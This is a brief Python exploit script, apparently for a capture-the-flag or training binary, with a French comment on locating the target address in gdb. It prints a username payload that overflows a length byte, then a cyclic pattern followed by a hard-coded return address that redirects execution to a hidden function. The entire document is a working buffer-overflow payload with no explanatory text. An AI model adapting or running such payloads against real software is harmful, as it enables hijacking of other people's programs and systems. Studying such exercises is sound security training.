import sys

username_payload = "A" * 40 + "\xff" + "\n"

#0x000055555555488c
#Pour trouver cette addre, il faut break main, run, puis info functions, sinon la fonction est juste en mode offset.

hack_addr = "\x8c\x48\x55\x55\x55\x55\x00\x00" 

msg_payload = "Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag" + hack_addr + "\n"

sys.stdout.write(username_payload)
sys.stdout.flush()
sys.stdout.write(msg_payload)
sys.stdout.flush()